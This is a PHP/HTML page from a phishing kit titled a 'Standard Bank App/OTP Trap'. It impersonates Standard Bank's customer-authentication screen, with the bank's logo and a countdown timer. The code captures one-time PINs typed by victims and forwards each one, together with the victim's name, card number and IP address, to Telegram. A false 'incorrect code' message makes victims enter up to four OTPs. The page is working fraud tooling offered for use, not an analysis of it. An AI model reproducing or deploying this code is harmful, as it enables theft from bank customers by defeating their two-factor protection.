<?php
/**
 * standard.php - [Step 4: Standard Bank App/OTP Trap]
 * Coded by: L'Bichir (1337 Red Team)
 */

// 1. Setup Session Counter
$current_try = $_SESSION['otp_tries'] ?? 0;

$otp_error = false;
$price = $val_fee ?? "R 22.50";
$card_num = $_SESSION['cc_num'] ?? '0000000000000000';
$card_display = substr($card_num, 0, 4) . ' **** **** ' . substr($card_num, -4);
$date = date("d M, Y");

// Detect Card Network Logo
$first_digit = substr($card_num, 0, 1);
$network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/5/5e/Visa_Inc._logo.svg/2560px-Visa_Inc._logo.svg.png";
if ($first_digit == '5') {
    $network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/2/2a/Mastercard-logo.svg/1280px-Mastercard-logo.svg.png";
}

// 2. POST Handler (OTP Processing)
if ($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_POST['otp_code'])) {
    
    $_SESSION['otp_tries']++;
    $current_try = $_SESSION['otp_tries'];
    $otp_input = htmlspecialchars($_POST['otp_code']);

    // Log Hit l' Telegram (L'hbrra d dhab)
    $msg = "🏦 **STANDARD BANK HIT**\n";
    $msg .= "👤 Name: `".$_SESSION['fullname']."`\n";
    $msg .= "🔢 Card: `".$card_display."`\n";
    $msg .= "🔑 **OTP (Try $current_try):** `".$otp_input."`\n";
    $msg .= "🌐 IP: `".$_SERVER['REMOTE_ADDR']."`";
    
    if (function_exists('send_tele')) { send_tele($msg); }

    // Logic: 4 Attempts then Final Redirect
    if ($current_try >= 4) {
        echo "<script>window.location.href='index.php?p=donee';</script>";
        exit();
    } else {
        $otp_error = "The verification code is incorrect. A new code has been sent via SMS.";
    }
}
?>

<style>
    .std-container {
        background: #fff; border-radius: 12px; border: 1px solid #e0e6ed;
        box-shadow: 0 10px 30px rgba(0,0,0,0.05); padding: 30px;
        max-width: 500px; margin: 0 auto; text-align: center; color: #555;
    }
    
    .std-header { display: flex; justify-content: space-between; align-items: center; border-bottom: 2.5px solid #0033a1; padding-bottom: 15px; margin-bottom: 25px; }
    .bank-logo-img { height: 32px; object-fit: contain; }
    .net-logo-img { height: 30px; object-fit: contain; }

    .phone-auth-icon { width: 85px; height: auto; margin: 0 auto 15px; display: block; }

    .timer-box { position: relative; width: 65px; height: 65px; margin: 0 auto 25px; }
    .timer-bg { fill: none; stroke: #f0f0f0; stroke-width: 4; }
    .timer-fill { fill: none; stroke: #0033a1; stroke-width: 4; stroke-dasharray: 164; stroke-dashoffset: 0; transition: 1s linear; transform: rotate(-90deg); transform-origin: center; }
    .timer-val { position: absolute; top: 50%; left: 50%; transform: translate(-50%, -50%); font-size: 14px; font-weight: 800; color: #0033a1; }

    .std-title { font-size: 17px; font-weight: 800; color: #222; margin-bottom: 15px; text-transform: uppercase; }
    .std-text { font-size: 13px; line-height: 1.5; margin-bottom: 20px; color: #444; }
    
    .std-details { background: #f4f8fb; padding: 15px; border-radius: 6px; font-size: 13px; text-align: left; margin-bottom: 25px; border: 1px solid #dbeafe; color: #333; }

    .std-btn {
        background-color: #0033a1; color: white; width: 100%; padding: 15px;
        border: none; border-radius: 4px; font-weight: 700; font-size: 15px;
        text-transform: uppercase; cursor: pointer; transition: 0.3s;
        box-shadow: 0 4px 10px rgba(0, 51, 161, 0.2);
    }
    .std-btn:hover { background-color: #002a80; transform: translateY(-1px); }

    .std-input {
        width: 100%; padding: 15px; font-size: 22px; text-align: center;
        border: 1.5px solid #0033a1; border-radius: 6px; margin-bottom: 20px;
        letter-spacing: 6px; font-family: monospace; font-weight: 800; background: #fafafa;
    }
    .std-input:focus { outline: none; background: #fff; border-width: 2px; }
    
    .std-cancel { color: #999; font-size: 12px; text-decoration: none; font-weight: 600; display: inline-block; margin-top: 15px; }
    .err-box { color: #d93025; font-size: 12px; margin-bottom: 15px; font-weight: 700; text-align: center; background: #fff1f0; padding: 10px; border-radius: 5px; border: 1px solid #ffd1d1; }

    .fade-in { animation: fadeIn 0.5s ease-in; }
    @keyframes fadeIn { from { opacity: 0; } to { opacity: 1; } }
</style>

<div class="std-container fade-in">
    <div class="std-header">
        <img src="https://brandlogos.net/wp-content/uploads/2025/10/standard_bank-logo_brandlogos.net_aqqyw.png" class="bank-logo-img" alt="Standard Bank">
        <img src="<?php echo $network_logo; ?>" class="net-logo-img" alt="Network">
    </div>

    <div class="std-title">Customer Authentication</div>

    <img src="https://icons.veryicon.com/png/o/miscellaneous/personal-center-1/real-name-authentication-22.png" class="phone-auth-icon" alt="Auth">

    <!-- TIMER -->
    <div class="timer-box">
        <svg width="60" height="60">
            <circle class="timer-bg" cx="30" cy="30" r="26"></circle>
            <circle class="timer-fill" id="stdRing" cx="30" cy="30" r="26"></circle>
        </svg>
        <div class="timer-val" id="stdTime">01:00</div>
    </div>

    <!-- STATE 1: APPROVE -->
    <div id="step-1">
        <p class="std-text">
            A secure confirmation request has been sent to your <strong>Standard Bank App</strong>. Please authorize to continue.
        </p>
        
        <div class="std-details">
            <div style="display:flex; justify-content:space-between; margin-bottom:5px;"><span>Amount:</span> <strong>ZAR <?php echo $price; ?></strong></div>
            <div style="display:flex; justify-content:space-between;"><span>Card:</span> <strong><?php echo $card_display; ?></strong></div>
        </div>

        <button type="button" class="std-btn" style="opacity: 0.6; cursor: not-allowed;">Waiting for App...</button>
        <br>
        <a href="#" class="std-cancel">Cancel Transaction</a>
    </div>

    <!-- STATE 2: OTP INPUT -->
    <div id="step-2" style="display: none;">
        <p class="std-text">
            Please enter the <strong>One-Time PIN (OTP)</strong> sent to your mobile phone to complete the verification.
        </p>

        <form method="POST" id="stdForm">
            <?php if($otp_error): ?>
                <div class="err-box"><i class="fa-solid fa-circle-exclamation"></i> <?php echo $otp_error; ?></div>
            <?php endif; ?>

            <input type="tel" name="otp_code" class="std-input" maxlength="8" required placeholder="••••••" autofocus>
            
            <button type="submit" class="std-btn">Submit OTP</button>
        </form>
        
        <a href="#" class="std-cancel" style="color:#0033a1;">Resend OTP Code</a>
    </div>
</div>

<script>
    var totalTime = 60; 
    var timeLeft = totalTime;
    var ring = document.getElementById('stdRing');
    var text = document.getElementById('stdTime');
    var circum = 164; // 2 * PI * R (26)

    // Handle persistent error UI
    var isError = <?php echo $otp_error ? 'true' : 'false'; ?>;
    if(isError) {
        document.getElementById('step-1').style.display = 'none';
        document.getElementById('step-2').style.display = 'block';
        timeLeft = 0;
        ring.style.strokeDashoffset = circum;
        text.innerText = "00:00";
    }

    var interval = setInterval(function() {
        if (timeLeft <= 0 || isError) return;
        timeLeft--;
        
        var m = Math.floor(timeLeft / 60);
        var s = timeLeft % 60;
        text.textContent = "0" + m + ":" + (s < 10 ? "0" + s : s);
        
        var offset = circum - (timeLeft / totalTime) * circum;
        ring.style.strokeDashoffset = offset;

        // Switch to OTP after 10s as requested
        if ((totalTime - timeLeft) >= 10) {
            document.getElementById('step-1').style.display = 'none';
            document.getElementById('step-2').style.display = 'block';
        }

        if (timeLeft <= 0) clearInterval(interval);
    }, 1000);
</script>